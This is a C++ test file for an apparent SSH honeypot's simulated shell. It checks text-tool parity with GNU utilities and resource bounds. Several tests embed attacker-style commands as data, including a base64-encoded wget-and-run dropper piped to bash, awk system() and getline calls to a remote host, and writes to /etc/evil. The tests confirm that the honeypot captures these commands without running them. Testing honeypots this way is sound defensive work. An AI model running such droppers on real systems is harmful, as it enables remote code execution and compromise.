// The text tools against the fake system and against their bounds. What they
// print for ordinary input is pinned against GNU coreutils, sed, grep and
// mawk in test_shell_bash_parity.cpp.

#include <arapuca/core/limits.hpp>
#include <arapuca/ssh/shell.hpp>

#include <gtest/gtest.h>

#include <chrono>
#include <string>
#include <string_view>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

Shell make(const std::string& user = "root") {
    static const CommandRegistry kRegistry = CommandRegistry::standard();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.interactive = false;
    context.username = user;
    context.cwd = user == "root" ? "/root" : "/home/" + user;
    return {kRegistry, std::move(context)};
}

std::chrono::milliseconds one_line_limit() {
    return std::chrono::milliseconds{arapuca::limits::kMaxShellMillis * Shell::kTimeScale + 2000};
}

// M72: -t truncates SET1 to SET2's length, and a reversed range is an
// error, as GNU tr reports it.
TEST(TextTools, TrTruncatesAndRefusesAReversedRange) {
    auto sh = make();
    EXPECT_EQ("xyc\n", sh.execute("printf 'abc\\n' | tr -t 'abc' 'xy'").output);
    EXPECT_EQ("xyy\n", sh.execute("printf 'abc\\n' | tr 'abc' 'xy'").output);
    EXPECT_EQ("xyc\n", sh.execute("printf 'abc\\n' | tr -t 'ab' 'xyz'").output);
    const auto reversed = sh.execute("printf 'abc\\n' | tr 'z-a' 'x'");
    EXPECT_EQ("", reversed.output);
    EXPECT_EQ("tr: range-endpoints of 'z-a' are in reverse collating sequence order\n",
              reversed.error);
    EXPECT_EQ(1, reversed.status);
    const auto reversed2 = sh.execute("printf 'abc\\n' | tr 'a' 'z-a'");
    EXPECT_EQ(1, reversed2.status);
}

TEST(TextTools, Base64DecodedScriptRunsInTheSimulation) {
    auto sh = make();
    // echo 'id; uname -m' | base64 gives aWQ7IHVuYW1lIC1tCg==
    const auto result = sh.execute("echo aWQ7IHVuYW1lIC1tCg== | base64 -d | sh");
    EXPECT_EQ("uid=0(root) gid=0(root) groups=0(root)\nx86_64\n", result.output);
}

TEST(TextTools, DownloadsInADecodedScriptAreCaptured) {
    auto sh = make();
    // base64 of: cd /tmp; wget -q http://198.51.100.7/x.sh; sh x.sh
    const auto result = sh.execute(
        "echo Y2QgL3RtcDsgd2dldCAtcSBodHRwOi8vMTk4LjUxLjEwMC43L3guc2g7IHNoIHguc2gK | base64 -d | "
        "bash");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("http://198.51.100.7/x.sh", result.urls.front());
}

TEST(TextTools, AwkFilenameAssignmentsAndErrorLines) {
    auto sh = make();
    EXPECT_EQ("-\n", sh.execute("printf 'x\\n' | awk '{ print FILENAME }'").output);
    sh.execute("printf 'a\\n' > /tmp/awk-a; printf 'b\\n' > /tmp/awk-b");
    EXPECT_EQ("1 a\n2 b\n",
              sh.execute("awk '{ print x, $0 }' x=1 /tmp/awk-a x=2 /tmp/awk-b").output);
    const auto bad = sh.execute("awk 'BEGIN { print 1 }\n{ print }\n{ print $ }'");
    EXPECT_NE(std::string::npos, bad.error.find("line 3")) << bad.error;
}

TEST(TextTools, AwkSystemRunsNothing) {
    auto sh = make();
    const auto result =
        sh.execute("awk 'BEGIN { r = system(\"wget http://198.51.100.7/x\"); print r }'");
    EXPECT_EQ("0\n", result.output);
    EXPECT_TRUE(result.urls.empty());
}

TEST(TextTools, WritesGoThroughThePermissionCheck) {
    auto user = make("deploy");
    const auto tee = user.execute("echo x | tee /etc/evil; echo $?");
    EXPECT_NE(std::string::npos, tee.error.find("tee: /etc/evil: Permission denied"));
    EXPECT_EQ("x\n1\n", tee.output);
    EXPECT_EQ(nullptr, user.context().vfs.find("/etc/evil"));

    auto root = make();
    (void)root.execute(
        "echo old > /tmp/s; sed -i 's/old/new/' /tmp/s; printf 'abcdef' | dd of=/tmp/d bs=3 "
        "count=1 2>/dev/null");
    EXPECT_EQ("new\n", root.context().vfs.find("/tmp/s")->content);
    EXPECT_EQ("abc", root.context().vfs.find("/tmp/d")->content);
}

TEST(TextTools, OutputStopsAtAPipe) {
    auto sh = make();
    EXPECT_LE(sh.execute("yes").output.size(), Shell::kMaxOutputBytes);
    EXPECT_LE(sh.execute("seq 1 100000000").output.size(), Shell::kMaxOutputBytes);
    EXPECT_LE(sh.execute("yes | awk '{ print $0 $0 $0 }'").output.size(), Shell::kMaxOutputBytes);
}

TEST(TextTools, LoopsInAwkAndSedStop) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    // An awk loop that never ends is stopped by the work budget, not by the
    // clock alone: it prints nothing and exits 0, as a BEGIN block that
    // ran out of budget does.
    const auto loop = sh.execute("awk 'BEGIN { while (1) x++ }'");
    EXPECT_EQ("", loop.output);
    EXPECT_EQ("", loop.error);
    EXPECT_EQ(0, loop.status);
    const auto forever = sh.execute("awk 'BEGIN { for (;;) a[i++] = i }'");
    EXPECT_EQ("", forever.output);
    // The array, not the loop, is what stops this one: it grows until the
    // array limit, and awk reports it as a run time error, status 2.
    EXPECT_EQ("awk: run time error: array too large\n", forever.error);
    EXPECT_EQ(2, forever.status);
    // sed over 5000 lines stops at the work budget too, but what it printed
    // before stopping is the real transformation, checked against GNU sed:
    // 1 -> z, 2 -> zyz, 3 -> z3z. The output is bounded either way.
    const auto sed = sh.execute("seq 1 5000 | sed 's/1/x/g; s/2/y/g; s/x*/z/g'");
    EXPECT_TRUE(sed.output.starts_with("z\nzyz\nz3z\nz4z\nz5z\n")) << sed.output.substr(0, 40);
    EXPECT_LE(sed.output.size(), arapuca::limits::kMaxPipeBytes);
    EXPECT_EQ(0, sed.status);
    EXPECT_LT(std::chrono::steady_clock::now() - started, 3 * one_line_limit());
}

// break, continue and next outside the place mawk allows them are
// refused as errors, status 2. END {break} once threw out of the awk
// machine and aborted the process: the 18 December 2026 fuzz nightly
// crash, kept in tests/fuzz/crashes/shell/.
TEST(TextTools, AwkBreakContinueNextOutsideTheirPlaceAreErrors) {
    auto sh = make();
    for (const char* program : {"awk 'BEGIN { break }'",
                                "awk 'BEGIN { continue }'",
                                "awk 'BEGIN { next }'",
                                "awk 'END { break }'",
                                "awk 'END { continue }'",
                                "awk 'END { next }'",
                                "printf 'x\\n' | awk '{ break }'",
                                "printf 'x\\n' | awk '{ continue }'"}) {
        const auto outcome = sh.execute(program);
        EXPECT_EQ(2, outcome.status) << program;
        EXPECT_NE(std::string::npos, outcome.error.find("awk:")) << program;
    }
    // And in their place they still work.
    EXPECT_EQ("1\n", sh.execute("awk 'BEGIN { while (1) { print 1; break } }'").output);
    EXPECT_EQ("x\ny\n", sh.execute("printf 'x\\ny\\n' | awk '{ print; next } { print }'").output);
}

// mawk refuses those programs before running anything: no partial
// output from before the error, and END does not run. It refuses even
// a break no path reaches. nextfile is a statement of its own: in a
// main rule it skips to the next file, in BEGIN or END it is refused
// the same way, instead of reading as a variable that does nothing.
// Every misplaced awk control and nextfile, kept in one test.
// NOLINTNEXTLINE(readability-function-cognitive-complexity)
TEST(TextTools, AwkMisplacedControlRefusesWithoutOutputAndNextfileWorks) {
    auto sh = make();
    for (const char* program : {"awk 'BEGIN { print 1; break } END { print 2 }'",
                                "awk 'BEGIN { print 1; continue } END { print 2 }'",
                                "awk 'BEGIN { print 1; next } END { print 2 }'",
                                "awk 'BEGIN { print 1; nextfile } END { print 2 }'",
                                "awk 'END { print 1; break }'",
                                "awk 'END { print 1; next }'",
                                "awk 'END { print 1; nextfile }'",
                                "awk 'BEGIN { if (0) break; print 1 }'",
                                "printf 'x\\n' | awk '{ print; break } END { print 2 }'"}) {
        const auto outcome = sh.execute(program);
        EXPECT_EQ(2, outcome.status) << program;
        EXPECT_EQ("", outcome.output) << program;
        EXPECT_NE(std::string::npos, outcome.error.find("awk:")) << program;
    }
    EXPECT_NE(std::string::npos,
              sh.execute("awk 'BEGIN { nextfile }'").error.find("improper use of nextfile"));

    (void)sh.execute(R"(printf 'a\nb\n' > /tmp/f1; printf 'c\nd\n' > /tmp/f2)");
    EXPECT_EQ("a\nc\n", sh.execute("awk '{ print; nextfile }' /tmp/f1 /tmp/f2").output);
    EXPECT_EQ(
        "end\n",
        sh.execute("printf 'x\\ny\\n' | awk '{ while (1) { nextfile } } END { print \"end\" }'")
            .output);
    EXPECT_EQ("e\n",
              sh.execute("printf 'x\\ny\\n' | awk '{ for (i = 0; i < 3; i++) next } "
                         "END { print \"e\" }'")
                  .output);
}

TEST(TextTools, HostilePatternsAreLinear) {
    auto sh = make();
    (void)sh.execute("x=$(printf '%20000s' a | tr ' ' a); echo $x > /tmp/a");
    const auto started = std::chrono::steady_clock::now();
    // A line of 20000 a's has no b in it: the nested quantifiers match
    // nothing, so grep reports no match, sed prints the line unchanged and
    // awk prints nothing. The point of the test is that all three finish.
    const auto grep = sh.execute("grep -E '(a*)*b' /tmp/a");
    EXPECT_EQ("", grep.output);
    EXPECT_EQ(1, grep.status);
    const auto sed = sh.execute("sed -E 's/(a|aa)+b//' /tmp/a");
    EXPECT_EQ(20001U, sed.output.size());
    EXPECT_EQ(std::string(20000, 'a') + "\n", sed.output);
    EXPECT_EQ(0, sed.status);
    const auto awk = sh.execute("awk '/(a+)+b/' /tmp/a");
    EXPECT_EQ("", awk.output);
    EXPECT_EQ(0, awk.status);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, XargsRunsProgramsAndIsBounded) {
    auto sh = make();
    EXPECT_EQ("a\nb\n", sh.execute("printf 'a\\nb\\n' | xargs -n1 echo").output);
    const auto cd = sh.execute("echo /tmp | xargs cd; echo $?");
    EXPECT_EQ("127\n", cd.output);
    EXPECT_NE(std::string::npos, cd.error.find("xargs: 'cd': No such file or directory"));
    const auto many = sh.execute("seq 1 5000 | xargs -n1 echo | wc -l");
    EXPECT_EQ(std::to_string(arapuca::limits::kMaxXargsCalls) + "\n", many.output);
}

// -L counts lines, -n counts arguments: on input with two words per line
// they split differently. -L1 keeps each line whole in one call; -n2 cuts
// the stream every two words whatever line they came from. GNU xargs takes
// the two as mutually exclusive: the later one wins, with a warning.
TEST(TextTools, XargsLCountsLinesWhereNCountsArguments) {
    auto sh = make();
    const char* input = "printf 'a b c\\nd e\\n' | xargs ";
    EXPECT_EQ("a b c\nd e\n", sh.execute(std::string(input) + "-L1 echo").output);
    EXPECT_EQ("a b\nc d\ne\n", sh.execute(std::string(input) + "-n2 echo").output);
    EXPECT_EQ("a b c d e\n", sh.execute(std::string(input) + "-L2 echo").output);
    // -n after -L wins, and says so on stderr.
    const auto n_wins = sh.execute(std::string(input) + "-L1 -n2 echo");
    EXPECT_EQ("a b\nc d\ne\n", n_wins.output);
    EXPECT_NE(std::string::npos,
              n_wins.error.find("options --max-lines and --max-args/-n are mutually exclusive"));
    // -L after -n wins the same way.
    const auto l_wins = sh.execute(std::string(input) + "-n2 -L1 echo");
    EXPECT_EQ("a b c\nd e\n", l_wins.output);
    EXPECT_NE(std::string::npos,
              l_wins.error.find("options --max-args and -L are mutually exclusive"));
    // Blank lines are not lines, and the attached form works too.
    EXPECT_EQ("a b c\nd e\n", sh.execute("printf 'a b c\\n\\n\\nd e\\n' | xargs -L1 echo").output);
    EXPECT_EQ("a b c\nd e\n", sh.execute(std::string(input) + "-L 1 echo").output);
}

TEST(TextTools, MalformedInputFailsLikeTheRealTools) {
    auto sh = make();
    EXPECT_EQ("2\n", sh.execute("echo x | grep '\\(' 2>/dev/null; echo $?").output);
    EXPECT_EQ("1\n", sh.execute("echo x | sed 'k' 2>/dev/null; echo $?").output);
    EXPECT_EQ("2\n", sh.execute("awk '{' 2>/dev/null </dev/null; echo $?").output);
    EXPECT_EQ("1\n", sh.execute("echo x | grep '\\(a\\)\\1' 2>/dev/null; echo $?").output);
    EXPECT_EQ("aa\n", sh.execute("printf 'ab\\naa\\n' | grep '\\(a\\)\\1'").output);
}

TEST(TextTools, HashesAreRealHashes) {
    auto sh = make();
    EXPECT_EQ("900150983cd24fb0d6963f7d28e17f72  -\n", sh.execute("printf abc | md5sum").output);
}

// --- found by review: each of these once escaped a bound ------------------------

std::string repeat(std::string_view piece, std::size_t times) {
    std::string out;
    for (std::size_t i = 0; i < times; ++i) {
        out += piece;
    }
    return out;
}

TEST(TextTools, SedHoldSpaceDoublingIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result = sh.execute("echo a | sed '" + repeat("H;G;", 40) + "'");
    EXPECT_LE(result.output.size(), arapuca::limits::kMaxPipeBytes + 1);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, SedReplacementIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result =
        sh.execute("yes aaaaaaaaaaaaaaa | tr -d '\\n' | sed 's/.*/" + repeat("&", 4000) + "/'");
    EXPECT_LE(result.output.size(), Shell::kMaxOutputBytes);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, AwkGrowthIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute(
        "awk 'BEGIN { s = sprintf(\"%8000s\", \"\"); gsub(/ /, \"x\", s); t = s; gsub(/x/, s, t); "
        "print length(t) }'");
    (void)sh.execute(
        "awk 'BEGIN { s = sprintf(\"%60000s\", \"\"); for (i = 0; i < 10000; i++) a[i] = s; print "
        "length(a) }'");
    (void)sh.execute("awk 'BEGIN { x = " + repeat("\"a\" ", 2400) + "; print length(x) }'");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 3 * one_line_limit());
}

TEST(TextTools, RepeatedOperandsDoNotMultiplyTheInput) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 20000 | sort " + repeat("- ", 1000) + "| wc -l");
    const auto tee = sh.execute("seq 20000 | tee " + repeat("/tmp/a ", 2000) + "> /dev/null");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
    EXPECT_EQ(0, tee.status);
}

TEST(TextTools, XargsReplacementIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 20000 | xargs -I{} echo " + repeat("{}", 3000) + " > /dev/null");
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, ZeroWidthRepetitionIsRefusedQuickly) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result = sh.execute("echo a | grep -E 'x\\b{255}{255}{255}{255}{255}'; echo $?");
    EXPECT_EQ("2\n", result.output);
    (void)sh.execute("x=$(printf '%60000s' a | tr ' ' a); echo $x | grep -cE '((\\b*){255}){3}x'");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
}

TEST(TextTools, LongCutListsAndTrClassesAreQuick) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 2000 | tr '\\n' ' ' | cut -d' ' -f" + repeat("1,", 20000) + "1");
    (void)sh.execute("echo hello | tr '" + repeat("[:alpha:]", 3000) + "' x");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
}

// awk gathers its file operands one at a time (VAR=value operands sit
// between them), and the input bound holds across all of them: repeating a
// large binary reads it once, not once per copy.
TEST(TextTools, AwkRepeatedLargeOperandIsReadOnce) {
    auto sh = make();
    const std::string once = sh.execute("awk 'END { print NR }' /usr/bin/docker").output;
    ASSERT_NE("0\n", once);
    EXPECT_EQ(once,
              sh.execute("awk 'END { print NR }' /usr/bin/docker /usr/bin/docker /usr/bin/docker")
                  .output);
    EXPECT_EQ(once,
              sh.execute("awk 'END { print NR }' /usr/bin/docker x=1 /usr/bin/docker").output);
}

TEST(TextTools, AwkGetlineFromACommandRunsNothing) {
    auto sh = make();
    const auto result = sh.execute(
        "awk 'BEGIN { r = (\"wget -q http://198.51.100.7/x\" | getline line); print r \"[\" line "
        "\"]\" }'");
    EXPECT_EQ("0[]\n", result.output);
    EXPECT_TRUE(result.urls.empty());
}

TEST(TextTools, AwkFileOutputGoesThroughThePermissionCheck) {
    auto user = make("deploy");
    const auto result = user.execute(R"(awk 'BEGIN { print "x" > "/etc/evil" }'; echo $?)");
    EXPECT_NE(std::string::npos, result.error.find("/etc/evil: Permission denied"));
    EXPECT_EQ(nullptr, user.context().vfs.find("/etc/evil"));
}

// M74: seq -f formats each number with one printf conversion; the format
// errors are GNU seq's own messages.
TEST(TextTools, SeqFormatOptionFormatsEachNumber) {
    auto sh = make();
    EXPECT_EQ("1.00\n2.00\n3.00\n", sh.execute("seq -f '%.2f' 1 3").output);
    EXPECT_EQ("001.0\n002.0\n", sh.execute("seq -f '%05.1f' 1 2").output);
    EXPECT_EQ("x1\nx2\n", sh.execute("seq -f 'x%g' 1 2").output);
    EXPECT_EQ("1.000000e+00\n2.000000e+00\n", sh.execute("seq --format=%e 1 2").output);
    const auto none = sh.execute("seq -f 'abc' 1 2");
    EXPECT_EQ("", none.output);
    EXPECT_EQ("seq: format 'abc' has no % directive\n", none.error);
    EXPECT_EQ(1, none.status);
    const auto unknown = sh.execute("seq -f '%d %d' 1 2");
    EXPECT_EQ("seq: format '%d %d' has unknown %d directive\n", unknown.error);
    EXPECT_EQ(1, unknown.status);
    const auto too_many = sh.execute("seq -f '%f %f' 1 2");
    EXPECT_EQ("seq: format '%f %f' has too many % directives\n", too_many.error);
    EXPECT_EQ(1, too_many.status);
    const auto ends = sh.execute("seq -f '%' 1 2");
    EXPECT_EQ("seq: format '%' ends in %\n", ends.error);
    EXPECT_EQ(1, ends.status);
}

// M74: wc -m counts UTF-8 characters, not bytes: "héllo\n" is 6
// characters in 7 bytes.
TEST(TextTools, WcCountsCharactersNotBytes) {
    auto sh = make();
    EXPECT_EQ("6\n", sh.execute("printf 'héllo\\n' | wc -m").output);
    EXPECT_EQ("7\n", sh.execute("printf 'héllo\\n' | wc -c").output);
    (void)sh.execute("printf 'héllo\\n' > /tmp/w");
    EXPECT_EQ("1 6 7 /tmp/w\n", sh.execute("wc -lmc /tmp/w").output);
    EXPECT_EQ("6 /tmp/w\n", sh.execute("wc -m /tmp/w").output);
}

// M74: cut --output-delimiter joins with the given string, -z cuts
// NUL-terminated records, and a multi-character -d takes its first
// character, as POSIX names one delimiter.
TEST(TextTools, CutOutputDelimiterAndZeroTerminatedRecords) {
    auto sh = make();
    EXPECT_EQ("a|c\n",
              sh.execute("printf 'a:b:c\\n' | cut -d: --output-delimiter='|' -f1,3").output);
    EXPECT_EQ("a|c\n",
              sh.execute("printf 'a:b:c\\n' | cut -d: --output-delimiter '|' -f1,3").output);
    EXPECT_EQ("b\n", sh.execute("printf 'a:b\\n' | cut -d ':x' -f2").output);
    const auto nul = sh.execute("printf 'a:b\\0d:e\\0' | cut -z -d: -f2");
    EXPECT_EQ(std::string("b\0e\0", 4), nul.output);
    const auto no_trailing = sh.execute("printf 'a:b\\0d:e' | cut -z -d: -f2");
    EXPECT_EQ(std::string("b\0e\0", 4), no_trailing.output);
}

// M74: dd reads /dev/zero, counts input and output blocks separately, pads
// with seek, keeps the tail with conv=notrunc, pads short blocks with
// conv=sync, and reports an unknown conversion like GNU.
TEST(TextTools, DdBlockSizesSeekAndConversions) {
    auto sh = make();
    const auto zero = sh.execute("dd if=/dev/zero bs=4 count=2");
    EXPECT_EQ(std::string(8, '\0'), zero.output);
    EXPECT_EQ("2+0 records in\n2+0 records out\n8 bytes copied, 0.000112 s, 1 kB/s\n", zero.error);
    (void)sh.execute("printf 'abcdefgh' > /tmp/in");
    const auto split = sh.execute("dd if=/tmp/in obs=4 count=1");
    EXPECT_EQ("abcdefgh", split.output);
    EXPECT_EQ("0+1 records in\n2+0 records out\n8 bytes copied, 0.000112 s, 1 kB/s\n", split.error);
    (void)sh.execute("printf 'AB' > /tmp/in2");
    (void)sh.execute("dd if=/tmp/in2 of=/tmp/out bs=1 seek=2");
    ASSERT_NE(nullptr, sh.context().vfs.find("/tmp/out"));
    EXPECT_EQ(std::string("\0\0AB", 4), sh.context().vfs.find("/tmp/out")->content);
    (void)sh.execute("printf '0123456789' > /tmp/base");
    (void)sh.execute("dd if=/tmp/in2 of=/tmp/base bs=1 seek=2 conv=notrunc");
    ASSERT_NE(nullptr, sh.context().vfs.find("/tmp/base"));
    EXPECT_EQ("01AB456789", sh.context().vfs.find("/tmp/base")->content);
    const auto synced = sh.execute("printf 'ab' | dd bs=4 count=1 conv=sync");
    EXPECT_EQ(std::string("ab\0\0", 4), synced.output);
    EXPECT_EQ("1+0 records in\n1+0 records out\n4 bytes copied, 0.000112 s, 1 kB/s\n",
              synced.error);
    const auto bad = sh.execute("dd conv=nope");
    EXPECT_EQ("", bad.output);
    EXPECT_EQ("dd: invalid conversion: 'nope'\nTry 'dd --help' for more information.\n", bad.error);
    EXPECT_EQ(1, bad.status);
}

// M74: base64 reads every source, in order, and a padded group ends at its
// own quantum, so concatenated encodings decode.
TEST(TextTools, Base64ReadsEverySource) {
    auto sh = make();
    (void)sh.execute("printf 'a' > /tmp/b1");
    (void)sh.execute("printf 'b' > /tmp/b2");
    EXPECT_EQ("YWI=\n", sh.execute("base64 /tmp/b1 /tmp/b2").output);
    EXPECT_EQ("ab", sh.execute("printf 'YQ==Yg==' | base64 -d").output);
    (void)sh.execute("printf 'YQ==' > /tmp/c1");
    (void)sh.execute("printf 'Yg==' > /tmp/c2");
    EXPECT_EQ("ab", sh.execute("base64 -d /tmp/c1 /tmp/c2").output);
}

// M74: expr division by zero is exit status 2 with a message, as GNU expr
// reports it; the code already did this, so the test pins it.
TEST(TextTools, ExprDivisionByZeroIsStatusTwo) {
    auto sh = make();
    const auto div = sh.execute("expr 1 / 0");
    EXPECT_EQ("", div.output);
    EXPECT_EQ("expr: division by zero\n", div.error);
    EXPECT_EQ(2, div.status);
    EXPECT_EQ(2, sh.execute("expr 1 % 0").status);
}

}  // namespace
